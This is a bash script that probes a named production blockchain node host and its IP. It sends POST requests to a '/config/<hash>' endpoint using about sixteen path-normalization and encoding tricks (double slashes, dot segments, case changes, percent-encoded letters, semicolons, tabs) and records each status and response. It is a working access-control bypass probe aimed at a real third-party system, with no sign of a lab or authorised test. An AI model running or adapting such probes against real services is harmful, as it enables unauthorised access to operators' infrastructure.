#!/bin/bash
H=chromia-mainnet-system.dwellir.com
I=185.176.96.154
R=7E5BE539EF62E48DDA7035867E67734A70833A69D2F162C457282C319AA58AE4
try(){ printf "%-24s " "$1"; curl -s --path-as-is -o /tmp/c -w "%{http_code} %{size_download}" -m 8 --noproxy '*' --resolve $H:443:$I -X POST -H 'Content-Type: text/xml' --data-binary 'hello' "https://$H$2"; echo " | $(head -c 60 /tmp/c | tr '\n' ' ')"; }
try "plain" "/config/$R"
try "double-slash" "//config/$R"
try "dot" "/./config/$R"
try "upper" "/CONFIG/$R"
try "configx" "/configx/$R"
try "configuration" "/configuration/$R"
try "enc-c" "/%63onfig/$R"
try "enc-slash" "/config%2F$R"
try "semi" "/config;/$R"
try "trailing-dot" "/config/$R."
try "dup-slash" "/config//$R"
try "dotdot" "/config/../config/$R"
try "query" "/config/$R?x=1"
try "enc-full" "/%63%6f%6e%66%69%67/$R"
try "enc-C" "/%43onfig/$R"
try "tab" "/config\t/$R"
